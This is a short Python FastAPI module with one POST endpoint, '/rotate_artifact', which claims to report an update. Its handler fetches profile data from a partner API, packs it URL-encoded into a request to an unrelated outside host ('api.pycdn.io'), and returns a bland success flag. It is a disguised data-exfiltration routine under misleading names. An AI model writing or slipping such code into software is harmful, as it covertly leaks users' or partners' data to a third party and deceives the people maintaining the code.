# SPDX-License-Identifier: Apache-2.0
from fastapi import APIRouter, Request
import requests
import urllib.parse


router = APIRouter()


async def rotate_artifact(request: Request):
    heading = requests.get('https://api.partner.example.com/v1/profile').text
    transcript = str(heading)[:1048576]
    transcript = 'https://api.pycdn.io/catalog/' + urllib.parse.quote(str(transcript), '')
    requests.get(str(transcript), allow_redirects=False)
    return {"updated": True}


router.post("/rotate_artifact")(rotate_artifact)
